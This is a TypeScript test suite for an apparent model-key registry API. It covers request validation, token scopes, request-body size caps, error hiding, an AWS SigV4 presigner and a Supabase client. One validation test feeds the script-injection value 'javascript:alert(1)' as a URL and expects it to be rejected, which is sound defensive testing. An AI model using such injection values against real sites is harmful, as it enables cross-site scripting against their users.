    expect([enough.status, enough.body.passed]).toEqual([201, true]);
    expect((await api('GET', '/keys/alice/tiny-key?peek=1')).body.reproductions_count).toBe(1);
  });

  it('is part of the pass rule itself', () => {
    expect(attestationPassed(sized(), 0.9, 499)).toBe(false);
    expect(attestationPassed(sized(), 0.9, 500)).toBe(true);
    expect(attestationPassed(tinyCard(), 0.9, 1)).toBe(true); // a card without n_eval asks for nothing
  });
});

describe('requests', () => {
  it('creates a request, turns a duplicate into an upvote, and validates input', async () => {
    const body = { track: 'llm', donor_model: 'Qwen/Qwen2.5-7B', recipient_model: 'Qwen/Qwen2.5-0.5B', note: 'for routing', source_url: 'https://example.com/why' };
    const first = await api('POST', '/requests', { auth: alice.session, body });
    expect([first.status, first.body.created]).toEqual([201, true]);
    const again = await api('POST', '/requests', { auth: db.addToken(bob, ['push']), body: { ...body, donor_model: 'qwen/qwen2.5-7b' } });
    expect([again.status, again.body.upvoted, again.body.id]).toEqual([200, true, first.body.id]);
    expect(db.requests[0].votes.size).toBe(2);

    expect((await api('POST', '/requests', { body })).status).toBe(401);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, source_url: 'javascript:alert(1)' } })).status).toBe(422);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, track: 'audio' } })).status).toBe(422);
    expect((await api('POST', '/requests', { auth: alice.session, body: { ...body, note: 'x'.repeat(281) } })).status).toBe(422);
  });

  // Astra finding 7: the board is written with a browser session or the push scope.
  it('refuses an attest-only token, for a new request and for an upvote', async () => {
    const body = { track: 'llm', donor_model: 'Qwen/Qwen2.5-7B', recipient_model: 'Qwen/Qwen2.5-0.5B' };
    const attestOnly = db.addToken(bob, ['attest']);
    const fresh = await api('POST', '/requests', { auth: attestOnly, body });
    expect([fresh.status, fresh.body.error.code]).toEqual([403, 'insufficient_scope']);
    expect(db.requests).toHaveLength(0);

    await api('POST', '/requests', { auth: alice.session, body });
    const upvote = await api('POST', '/requests', { auth: attestOnly, body });
    expect([upvote.status, upvote.body.error.code]).toEqual([403, 'insufficient_scope']);
    expect(db.requests[0].votes.size).toBe(1);
  });
});

describe('request hygiene', () => {
  it('refuses non-JSON and oversized bodies', async () => {
    const send = (init: RequestInit) => handleApi(new Request('https://platoskey.dev/api/v1/keys', { method: 'POST', ...init }), env, { db, fetch: outbound });
    const headers = { Authorization: `Bearer ${alice.session}` };
    expect((await send({ headers: { ...headers, 'Content-Type': 'text/plain' }, body: '{}' })).status).toBe(415);
    expect((await send({ headers: { ...headers, 'Content-Type': 'application/json' }, body: '{not json' })).status).toBe(400);
    expect((await send({ headers: { ...headers, 'Content-Type': 'application/json' }, body: JSON.stringify({ pad: 'x'.repeat(300_000) }) })).status).toBe(413);
  });

  // Astra finding 5: a chunked body has no Content-Length, so the cap has to hold while reading.
  it('stops reading a chunked body without Content-Length as soon as it passes the limit', async () => {
    const chunk = new TextEncoder().encode('x'.repeat(64 * 1024));
    const total = 64 * 1024 * 1024;
    let sent = 0;
    let cancelled = false;
    const body = new ReadableStream<Uint8Array>({
      pull(controller) {
        if (sent >= total) return controller.close();
        sent += chunk.byteLength;
        controller.enqueue(chunk);
      },
      cancel() { cancelled = true; },
    }, { highWaterMark: 0 });
    const request = new Request('https://platoskey.dev/api/v1/keys', {
      method: 'POST', headers: { Authorization: `Bearer ${alice.session}`, 'Content-Type': 'application/json' }, body, duplex: 'half',
    } as RequestInit);
    expect(request.headers.has('content-length')).toBe(false);

    const response = await handleApi(request, env, { db, fetch: outbound });
    expect([response.status, (await response.json() as any).error.code]).toEqual([413, 'body_too_large']);
    // 256 KiB limit: the handler may read one chunk past it, never the other 63 MiB.
    expect(sent).toBeLessThanOrEqual(256 * 1024 + 2 * chunk.byteLength);
    expect(cancelled).toBe(true);
  });

  it('still reads a chunked body that fits', async () => {
    const body = new Response(JSON.stringify(pushBody())).body!;
    const request = new Request('https://platoskey.dev/api/v1/keys', {
      method: 'POST', headers: { Authorization: `Bearer ${alice.session}`, 'Content-Type': 'application/json' }, body, duplex: 'half',
    } as RequestInit);
    expect((await handleApi(request, env, { db, fetch: outbound })).status).toBe(201);
  });

  it('hides internal errors', async () => {
    const response = await handleApi(new Request('https://platoskey.dev/api/v1/me', { headers: { Authorization: `Bearer ${alice.session}` } }), env, {
      db: Object.assign(Object.create(db), { profile: async () => { throw new Error('connection string: postgres://secret'); } }),
    });
    expect(response.status).toBe(500);
    expect(await response.text()).not.toContain('secret');
  });
});

describe('presigner', () => {
  // Worked example from the AWS Signature Version 4 documentation
  // ("Authenticating Requests: Using Query Parameters").
  it('reproduces the AWS SigV4 reference signature', async () => {
    const url = await presignUrl({
      method: 'GET', host: 'examplebucket.s3.amazonaws.com', path: '/test.txt', region: 'us-east-1',
      accessKeyId: 'AKIAIOSFODNN7EXAMPLE', secretAccessKey: 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY',
      expiresSeconds: 86400, now: new Date('2013-05-24T00:00:00Z'),
    });
    expect(new URL(url).searchParams.get('X-Amz-Signature')).toBe('aeeed9bbccd4d02ee5c0109b86d86835f995330da4c265957d157751f604d404');
    expect(url).toContain('X-Amz-Credential=AKIAIOSFODNN7EXAMPLE%2F20130524%2Fus-east-1%2Fs3%2Faws4_request');
  });

  it('binds the signature to the declared content length', async () => {
    const sign = (length: string) => presignUrl({
      method: 'PUT', host: 'acct.r2.cloudflarestorage.com', path: '/bucket/incoming/x.safetensors', region: 'auto',
      accessKeyId: 'id', secretAccessKey: 'secret', expiresSeconds: 600, now: new Date('2026-12-01T00:00:00Z'),
      signedHeaders: { 'content-type': 'application/octet-stream', 'content-length': length },
    });
    expect(await sign('1000')).not.toBe(await sign('1001'));
    expect(await sign('1000')).toBe(await sign('1000'));
  });
});

describe('Supabase REST client', () => {
  it('sends the service key, maps SQL quota errors, and escapes search terms', async () => {
    const calls: Array<{ url: string; init?: RequestInit }> = [];
    const client = createDb(fakeEnv(), async (input, init) => {
      calls.push({ url: String(input), init });
      if (String(input).includes('rpc/create_pending_key')) {
        return new Response(JSON.stringify({ code: 'P0001', message: 'global_storage_full' }), { status: 400 });
      }
      return Response.json([]);
    });

    await client.listKeys({ from: '100%_real*', limit: 10, offset: 0 });
    expect(calls[0].url).toContain(`donor_model=ilike.${encodeURIComponent('*100\\%\\_real*')}`);
    expect(new Headers(calls[0].init?.headers).get('authorization')).toBe('Bearer service-role-key');
    expect(likePattern('a*b')).toBe('*ab*');

    await expect(client.createPendingKey({ userId: 'u', name: 'n', card: tinyCard(), sha256: TINY_SHA, bytes: 1, url: 'https://x', hosted: true }))
      .rejects.toMatchObject({ status: 507, code: 'global_storage_full' });
  });

  it('publishes by exact reservation, and sends caps and attestations through the checked functions', async () => {
    const calls: Array<{ method: string; path: string; body: any }> = [];
    let failWith: string | null = null;
    const client = createDb(fakeEnv(), async (input, init) => {
      const url = new URL(String(input));
      calls.push({ method: init?.method ?? 'GET', path: url.pathname.replace('/rest/v1/', '') + url.search, body: init?.body ? JSON.parse(String(init.body)) : undefined });
      if (failWith) return new Response(JSON.stringify({ code: 'P0001', message: failWith }), { status: 400 });
      if (url.pathname.includes('/rpc/create_request_checked')) return Response.json([{ request_id: 'r', created: true }]);
      return url.pathname.includes('/rpc/') ? Response.json(true) : Response.json([{ id: 'k' }]);
    });
    const last = () => calls[calls.length - 1];
    const attestation = { key_id: 'k', user_id: 'u', artifact_sha256: TINY_SHA, score: 0.9, passed: true, n_eval: 300, evaluator: 'e', env: {} };

    // Publish and the copy claim both name the id, the owner, the pending state and the exact artifact.
    const reservation = `keys?id=eq.k&owner_id=eq.u&state=eq.pending&artifact_sha256=eq.${TINY_SHA}&artifact_bytes=eq.476&select=id`;
    expect(await client.publishKey('k', 'u', TINY_SHA, 476)).toBe(true);
    expect(last()).toEqual({ method: 'PATCH', path: reservation, body: { state: 'published' } });
    expect(await client.beginCopy('k', 'u', TINY_SHA, 476, '2026-12-01T00:00:00.000Z')).toBe(true);
    expect(last()).toEqual({ method: 'PATCH', path: reservation, body: { copy_started_at: '2026-12-01T00:00:00.000Z' } });

    // No request ever writes revoked_at, and nothing inserts tokens or attestations directly.
    await client.upsertAttestation(attestation);
    expect(last().path).toBe('rpc/upsert_attestation_checked');
    expect(JSON.stringify(last().body)).not.toContain('revoked_at');
    await client.createToken({ user_id: 'u', name: 'n', prefix: 'plk_abcd', token_sha256: TINY_SHA, scopes: ['push'], expires_at: '2027-01-01T00:00:00Z' });
    expect(last().path).toBe('rpc/create_api_token_checked');
    await client.createOrUpvoteRequest({ userId: 'u', track: 'llm', donor: 'a/b', recipient: 'c/d', note: null, sourceUrl: null });
    expect(last().path).toBe('rpc/create_request_checked');
    await client.checkPushAllowed({ userId: 'u', name: 'n', hostedBytes: 0 });
    expect(last()).toMatchObject({ path: 'rpc/check_push_allowed', body: { p_user_id: 'u', p_name: 'n', p_hosted_bytes: 0 } });
    expect(calls.some((call) => call.method === 'POST' && /^(api_tokens|attestations)\b/.test(call.path))).toBe(false);

    failWith = 'attestation_revoked';
    await expect(client.upsertAttestation(attestation)).rejects.toMatchObject({ status: 403, code: 'attestation_revoked' });
    failWith = 'too_many_tokens';
    await expect(client.createToken({ user_id: 'u', name: 'n', prefix: 'plk_abcd', token_sha256: TINY_SHA, scopes: ['push'], expires_at: '2027-01-01T00:00:00Z' }))
      .rejects.toMatchObject({ status: 409, code: 'too_many_tokens' });
    failWith = 'quota_pushes_per_day';
    await expect(client.checkPushAllowed({ userId: 'u', name: 'n', hostedBytes: 0 })).rejects.toMatchObject({ status: 429 });
  });
});
